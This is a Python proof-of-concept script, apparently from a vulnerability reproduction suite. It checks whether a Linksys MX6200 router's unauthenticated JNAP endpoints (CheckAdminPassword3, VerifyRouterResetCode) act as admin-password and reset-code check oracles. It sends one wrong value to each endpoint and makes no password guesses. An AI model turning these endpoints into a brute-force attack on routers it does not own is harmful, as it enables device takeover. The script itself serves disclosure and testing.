#!/usr/bin/env python3
# Protocol: last stdout line is "REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>" printed by _common.finish().
"""VULN-admin-auth-oracle - unauthenticated admin-password / router-reset-code
check oracles on Linksys MX6200 1.0.14.216738.

core/CheckAdminPassword3 (unauthenticated) validates a supplied admin password
through device.checkAdminPassword2 and returns per-request attempt/delay
counters (ErrorInvalidAdminPassword + attemptsRemaining / delayTimeRemaining /
ErrorAdminAccountLocked), while the same predicate behind core/
CheckAdminPassword2 is auth-protected.  nodes/setup/VerifyRouterResetCode
(unauthenticated, by design for local onboarding) similarly returns
ErrorInvalidResetCode with attemptsRemaining / lockoutExpirationTime.

The PoC sends one wrong value to each oracle and asserts the error shape
(never a password guess).
"""
import argparse
import sys

from _common import Checks, finish, jnap, nonce, parse_target


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="http://host:port (80 port)")
    args = ap.parse_args()
    scheme, host, port = parse_target(args.target, "http")
    n = nonce()
    print(f"target={args.target} host={host} http={port} nonce={n}")

    checks = Checks()

    st, j, _ = jnap(host, port, "core/CheckAdminPassword2",
                    {"adminPassword": "wrong-" + n}, creds=None)
    checks.add("control: auth-protected core/CheckAdminPassword2 without credentials -> _ErrorUnauthorized",
               (j or {}).get("result") == "_ErrorUnauthorized",
               f"result={(j or {}).get('result')}")

    st, j, txt = jnap(host, port, "core/CheckAdminPassword3",
                      {"adminPassword": "wrong-" + (n or "probe")}, creds=None)
    res = (j or {}).get("result")
    out = (j or {}).get("output") or {}
    ok_pw = res in ("ErrorInvalidAdminPassword", "ErrorPasswordCheckDelayed",
                    "ErrorAdminAccountLocked") and (
        "attemptsRemaining" in out or "delayTimeRemaining" in out
        or res == "ErrorAdminAccountLocked")
    checks.add("unauth core/CheckAdminPassword3 evaluates a password and returns attempt counters",
               ok_pw, f"result={res} output={out}")

    st, j, txt = jnap(host, port, "nodes/setup/VerifyRouterResetCode",
                      {"resetCode": "WRONG-" + (n or "probe")}, creds=None)
    res2 = (j or {}).get("result")
    out2 = (j or {}).get("output") or {}
    ok_rc = res2 in ("ErrorInvalidResetCode",
                     "ErrorConsecutiveInvalidResetCodeEntered") and bool(out2)
    checks.add("unauth VerifyRouterResetCode evaluates a reset code and returns attempt/lock info",
               ok_rc, f"result={res2} output={out2}")

    if checks.all_ok:
        finish("PASS",
               "unauthenticated core/CheckAdminPassword3 returned " + str(res) + " " +
               str(out) + " and VerifyRouterResetCode returned " + str(res2) + " " + str(out2) +
               "; auth-protected CheckAdminPassword2 -> _ErrorUnauthorized")
    finish("FAIL", "failed: " + ",".join(i["name"] for i in checks.items if not i["ok"]))


if __name__ == "__main__":
    try:
        sys.exit(main() or 0)
    except SystemExit:
        raise
    except Exception as e:  # noqa: BLE001
        finish("FAIL", f"PoC exception: {type(e).__name__}: {e}")
